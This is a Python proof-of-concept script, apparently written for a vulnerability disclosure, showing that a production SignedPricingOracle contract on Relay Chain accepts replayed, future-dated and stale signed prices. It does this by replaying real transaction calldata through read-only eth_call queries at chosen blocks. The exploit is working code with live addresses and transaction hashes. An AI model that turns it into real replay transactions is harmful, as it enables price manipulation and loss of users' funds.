#!/usr/bin/env python3
"""PoC (Python, no Foundry needed) — SignedPricingOracle accepts future-dated,
stale and replayable signed prices (Relay bug #4, S3).

What it does, read-only (eth_getTransactionByHash + eth_call only, no tx sent):
  1. Fetches a real production trigger() tx from Relay Chain.
  2. Extracts its exact (currencies, extraData) oracle call.
  3. Replays that exact call via eth_call at a DIFFERENT historical block and
     prints the Price[] the prod oracle returns.
  4. Verifies the captured signature recovers to SOLVER() (pure-python
     secp256k1 recovery, no new signature needed — the signature is public
     in trigger calldata, which is the bug).

Cases:
  replay        tx 0x75d6... (block 5918170) replayed at block 5918300
                -> price already consumed once is accepted AGAIN.
  future-dated  same tx replayed at block 5918169 (publishTime 10s in future)
  future-extreme tx 0x3aaa... (block 6575399) replayed at block 6575398
                -> publishTime 73s in the future, accepted.
  stale         tx 0x105b... (block 5426778) replayed at block 5426777
                -> price 1,066s old (maxAge of any route is 300s), accepted.
  expired       same as replay but at block 5919000 (past expiration)
                -> MUST revert PriceExpired (control: expiry is the only check).

Usage:
  python3 replay_poc.py            # run all cases
  python3 replay_poc.py replay     # run one case
Requires: python3 standard library ONLY (keccak is implemented in pure
Python inside this file). No pip installs, no Foundry, no API keys.
"""
import json
import sys

# ------------------------------------------- pure-python Keccak-256 (no deps)
_MASK = (1 << 64) - 1
_RC = [
    0x0000000000000001, 0x0000000000008082, 0x800000000000808A,
    0x8000000080008000, 0x000000000000808B, 0x0000000080000001,
    0x8000000080008081, 0x8000000000008009, 0x000000000000008A,
    0x0000000000000088, 0x0000000080008009, 0x000000008000000A,
    0x000000008000808B, 0x800000000000008B, 0x8000000000008089,
    0x8000000000008003, 0x8000000000008002, 0x8000000000000080,
    0x000000000000800A, 0x800000008000000A, 0x8000000080008081,
    0x8000000000008080, 0x0000000080000001, 0x8000000080008008,
]
# rotation offsets r[x][y], flattened as r[x + 5*y]
_R = [0, 1, 62, 28, 27, 36, 44, 6, 55, 20, 3, 10, 43, 25, 39,
      41, 45, 15, 21, 8, 18, 2, 61, 56, 14]

def _rol(x, n):
    return ((x << n) | (x >> (64 - n))) & _MASK

def _keccak_f(state):
    for rnd in range(24):
        c = [state[x] ^ state[x + 5] ^ state[x + 10] ^ state[x + 15] ^ state[x + 20]
             for x in range(5)]
        d = [c[(x + 4) % 5] ^ _rol(c[(x + 1) % 5], 1) for x in range(5)]
        for x in range(5):
            for y in range(5):
                state[x + 5 * y] ^= d[x]
        b = [0] * 25
        for x in range(5):
            for y in range(5):
                b[y + 5 * ((2 * x + 3 * y) % 5)] = _rol(state[x + 5 * y], _R[x + 5 * y])
        for x in range(5):
            for y in range(5):
                state[x + 5 * y] = (b[x + 5 * y]
                                    ^ ((~b[(x + 1) % 5 + 5 * y]) & b[(x + 2) % 5 + 5 * y]))
        state[0] ^= _RC[rnd]
    return state

def keccak256(data: bytes) -> bytes:
    rate = 136  # 1088-bit rate
    state = [0] * 25
    padded = bytearray(data)
    padded.append(0x01)
    while len(padded) % rate != 0:
        padded.append(0x00)
    padded[-1] |= 0x80
    for off in range(0, len(padded), rate):
        block = padded[off:off + rate]
        for i in range(rate // 8):
            state[i] ^= int.from_bytes(block[i * 8:(i + 1) * 8], "little")
        state = _keccak_f(state)
    return b"".join(state[i].to_bytes(8, "little") for i in range(4))

RPC = "https://rpc.chain.relay.link"
ORACLE = "0xb1a79a089ad4a43ecd57db9dcc95668c2b794dbc"
SOLVER = "0xf70da97812cb96acdf810712aa562db8dfa3dbef"

# ---------------------------------------------------------------- RPC helpers
# Transport is curl, not urllib: https://rpc.chain.relay.link intermittently
# drops urllib connections (RemoteDisconnected), while identical curl
# requests succeed reliably.
def rpc(method, params):
    import subprocess
    import time

    payload = json.dumps(
        {"jsonrpc": "2.0", "id": 1, "method": method, "params": params}
    )
    last_err = None
    for attempt in range(4):
        try:
            p = subprocess.run(
                ["curl", "-s", "-m", "60", "-X", "POST", RPC,
                 "-H", "Content-Type: application/json", "-d", payload],
                capture_output=True, timeout=70,
            )
            resp = json.loads(p.stdout.decode())
            if "error" in resp:
                raise RuntimeError(resp["error"])
            return resp["result"]
        except Exception as e:  # noqa: BLE001 - retry transient RPC errors
            last_err = e
            time.sleep(2 * (attempt + 1))
    raise RuntimeError(f"RPC {method} failed after retries: {last_err}")

def k256(b):
    return keccak256(b)

def u256b(n):
    return n.to_bytes(32, "big")

def block_timestamp(block):
    return int(rpc("eth_getBlockByNumber", [hex(block), False])["timestamp"], 16)

# ------------------------------------------------------- trigger calldata decode
def u256(b, o):
    return int.from_bytes(b[o:o + 32], "big")

def dyn_str(b, tstart, wpos):
    o = tstart + u256(b, wpos)
    ln = u256(b, o)
    return b[o + 32:o + 32 + ln].decode()

def dyn_bytes(b, tstart, wpos):
    o = tstart + u256(b, wpos)
    ln = u256(b, o)
    return b[o + 32:o + 32 + ln]

def decode_trigger(hexdata):
    """Return (currencies, extraData_raw_bytes, signed_prices)."""
    b = bytes.fromhex(hexdata[2:] if hexdata.startswith("0x") else hexdata)
    assert b[:4].hex() == "7b5ff3e6", b[:4].hex()
    body = b[4:]
    cur_off = u256(body, 128)
    co = cur_off
    n = u256(body, co)
    curs = []
    for i in range(n):
        eo = co + 32 + u256(body, co + 32 + i * 32)
        curs.append({
            "chainId": dyn_str(body, eo, eo),
            "currency": "0x" + dyn_bytes(body, eo, eo + 32).hex(),
        })
    ed = dyn_bytes(body, 0, 160)  # raw abi-encoded SignedPrice[]
    signed = decode_signed(ed)
    return curs, ed, signed

def decode_signed(ed):
    if len(ed) < 64:
        return []
    off = u256(ed, 0)
    n = u256(ed, off)
    out = []
    for i in range(n):
        eo = off + 32 + u256(ed, off + 32 + i * 32)
        out.append({
            "chainId": dyn_str(ed, eo, eo),
            "currency": "0x" + dyn_bytes(ed, eo, eo + 32).hex(),
            "usdPrice": u256(ed, eo + 64),
            "usdPriceDecimals": u256(ed, eo + 96),
            "currencyDecimals": u256(ed, eo + 128),
            "publishTime": u256(ed, eo + 160),
            "expiration": u256(ed, eo + 192),
            "signature": "0x" + dyn_bytes(ed, eo, eo + 224).hex(),
        })
    return out

# ------------------------------------------------------------ ABI encode / decode
def enc_bytes(b):
    return u256b(len(b)) + b + b"\x00" * ((32 - len(b) % 32) % 32)

def enc_currency(c):
    chain_enc = enc_bytes(c["chainId"].encode())
    cur_enc = enc_bytes(bytes.fromhex(c["currency"][2:]))
    return u256b(64) + u256b(64 + len(chain_enc)) + chain_enc + cur_enc

def enc_currencies(curs):
    # ABI: element offsets are relative to the first offset word, i.e.
    # array_start + 32 (the length word is NOT counted). So the first
    # element sits at offset 32 * n, not 32 + 32 * n.
    elems = [enc_currency(c) for c in curs]
    out = u256b(len(curs))
    off = 32 * len(curs)
    for e in elems:
        out += u256b(off)
        off += len(e)
    for e in elems:
        out += e
    return out

def encode_call(currencies, extra_data):
    sel = k256(b"resolveUsdPrices((string,bytes)[],bytes)")[:4]
    curs_enc = enc_currencies(currencies)
    ed_enc = enc_bytes(extra_data)
    return "0x" + (sel + u256b(64) + u256b(64 + len(curs_enc)) + curs_enc + ed_enc).hex()

def decode_prices(raw):
    b = bytes.fromhex(raw[2:])
    n = u256(b, 32)
    out = []
    base = 64
    for i in range(n):
        o = base + i * 160
        out.append({
            "usdPrice": u256(b, o),
            "usdPriceDecimals": u256(b, o + 32),
            "currencyDecimals": u256(b, o + 64),
            "publishTime": u256(b, o + 96),
            "expiration": u256(b, o + 128),
        })
    return out

# ------------------------------------------------- EIP-712 signature verification
P = 0xfffffffffffffffffffffffffffffffffffffffffffffffffffffffefffffc2f
N = 0xfffffffffffffffffffffffffffffffebaaedce6af48a03bbfd25e8cd0364141
Gx = 0x79be667ef9dcbbac55a06295ce870b07029bfcdb2dce28d959f2815b16f81798
Gy = 0x483ada7726a3c4655da4fbfc0e1108a8fd17b448a68554199c47d08ffb10d4b8

def _inv(a, m):
    return pow(a, -1, m)

def _add(p, q):
    if p is None:
        return q
    if q is None:
        return p
    x1, y1 = p
    x2, y2 = q
    if x1 == x2 and y1 != y2:
        return None
    if x1 == x2:
        m = (3 * x1 * x1) * _inv(2 * y1, P) % P
    else:
        m = (y2 - y1) * _inv(x2 - x1, P) % P
    x3 = (m * m - x1 - x2) % P
    return (x3, (m * (x1 - x3) - y1) % P)

def _mul(k, pt):
    r = None
    while k:
        if k & 1:
            r = _add(r, pt)
        pt = _add(pt, pt)
        k >>= 1
    return r

def recover(digest, sig):
    r = int.from_bytes(sig[0:32], "big")
    s = int.from_bytes(sig[32:64], "big")
    v = sig[64]
    recid = v - 27 if v >= 27 else v
    x = r + (recid // 2) * N
    if x >= P:
        return None
    y2 = (pow(x, 3, P) + 7) % P
    y = pow(y2, (P + 1) // 4, P)
    if pow(y, 2, P) != y2:
        return None
    if (y & 1) != (recid & 1):
        y = P - y
    R = (x, y)
    e = int.from_bytes(digest, "big")
    rinv = _inv(r, N)
    Q = _add(_mul((-e * rinv) % N, (Gx, Gy)), _mul((s * rinv) % N, R))
    if Q is None:
        return None
    return "0x" + k256(Q[0].to_bytes(32, "big") + Q[1].to_bytes(32, "big"))[-20:].hex()

TYPEHASH = k256(b"SignedPrice(string chainId,bytes currency,uint256 usdPrice,uint8 usdPriceDecimals,uint8 currencyDecimals,uint256 publishTime,uint256 expiration)")
DOMAIN = k256(
    k256(b"EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)")
    + k256(b"SignedPricingOracle") + k256(b"1") + u256b(537713)
    + bytes.fromhex("b1a79a089ad4a43ecd57db9dcc95668c2b794dbc".rjust(64, "0"))
)

def price_digest(sp):
    sh = k256(TYPEHASH + k256(sp["chainId"].encode())
              + k256(bytes.fromhex(sp["currency"][2:]))
              + u256b(sp["usdPrice"]) + u256b(sp["usdPriceDecimals"])
              + u256b(sp["currencyDecimals"]) + u256b(sp["publishTime"])
              + u256b(sp["expiration"]))
    return k256(b"\x19\x01" + DOMAIN + sh)

# ---------------------------------------------------------------------- cases
CASES = {
    "replay": {
        "tx": "0x75d61174dd2b0970f4d2fec65ad501ab46c66981d8c7ccb098c4cc865edf4d36",
        "fork_block": 5918300,
        "expect": "accept",
        "note": "price already consumed at block 5918170; replayed 360 blocks later",
    },
    "future-dated": {
        "tx": "0x75d61174dd2b0970f4d2fec65ad501ab46c66981d8c7ccb098c4cc865edf4d36",
        "fork_block": 5918169,
        "expect": "accept",
        "note": "publishTime 1792709414 is 10s in the future at this block",
    },
    "future-extreme": {
        "tx": "0x3aaa291190952297fde0d15b21c9dfe69bb3cae21464dd4c7e71b388207b8d2b",
        "fork_block": 6575398,
        "expect": "accept",
        "note": "publishTime 1794583213 is 73s in the future at this block",
    },
    "stale": {
        "tx": "0x105b19912af8c396dea9951facd98b18f21e673895d1d970f2013919566a5091",
        "fork_block": 5426777,
        "expect": "accept",
        "note": "price is 1,066s old at this block (maxAge of any route: 300s)",
    },
    "expired": {
        "tx": "0x75d61174dd2b0970f4d2fec65ad501ab46c66981d8c7ccb098c4cc865edf4d36",
        "fork_block": 5919000,
        "expect": "revert",
        "note": "CONTROL: block timestamp past expiration; must revert PriceExpired",
    },
}

PRICE_EXPIRED_SEL = k256(b"PriceExpired(uint256,uint256)")[:4].hex()

def run_case(name, cfg):
    print(f"\n=== {name}: {cfg['note']}")
    tx = rpc("eth_getTransactionByHash", [cfg["tx"]])
    assert tx and tx.get("input"), f"tx not found: {cfg['tx']}"
    curs, extra_data, signed = decode_trigger(tx["input"])
    print(f"  trigger tx {cfg['tx'][:14]}... block {int(tx['blockNumber'], 16)}")
    for sp in signed:
        signer = recover(price_digest(sp), bytes.fromhex(sp["signature"][2:]))
        print(f"  signed price: {sp['chainId']} {sp['currency'][:16]}... "
              f"usdPrice={sp['usdPrice']} dec={sp['usdPriceDecimals']} "
              f"publish={sp['publishTime']} exp={sp['expiration']} "
              f"-> recovered signer {signer} "
              f"({'== SOLVER' if signer and signer.lower() == SOLVER else 'MISMATCH'})")
        assert signer and signer.lower() == SOLVER, "signature is not solver-signed!"
    blk = cfg["fork_block"]
    ts = block_timestamp(blk)
    print(f"  replaying exact oracle call at block {blk} (timestamp {ts})")
    data = encode_call(curs, extra_data)
    try:
        out = rpc("eth_call", [{"to": ORACLE, "data": data}, hex(blk)])
    except RuntimeError as e:
        if cfg["expect"] == "revert":
            err = str(e)
            ok = PRICE_EXPIRED_SEL in err.lower()
            print(f"  REVERTED as expected: {err[:160]}")
            print(f"  PriceExpired selector present: {ok}")
            assert ok, "reverted, but NOT with PriceExpired"
            print("  PASS (control): expiry is the only time check")
            return True
        raise
    prices = decode_prices(out)
    print(f"  oracle returned {len(prices)} price(s):")
    for p in prices:
        print(f"    usdPrice={p['usdPrice']} dec={p['usdPriceDecimals']} "
              f"cdec={p['currencyDecimals']} publish={p['publishTime']} "
              f"exp={p['expiration']}")
    assert cfg["expect"] == "accept", "expected revert, got prices"
    for sp, p in zip(signed, prices):
        assert p["usdPrice"] == sp["usdPrice"], "returned price != signed price"
        assert p["publishTime"] == sp["publishTime"]
        assert p["expiration"] == sp["expiration"]
    print("  PASS: signed price(s) accepted")
    return True

def main():
    only = sys.argv[1] if len(sys.argv) > 1 else None
    names = [only] if only else list(CASES)
    for name in names:
        assert name in CASES, f"unknown case {name}; choose from {list(CASES)}"
        run_case(name, CASES[name])
    print("\nALL CASES PASSED")

if __name__ == "__main__":
    main()
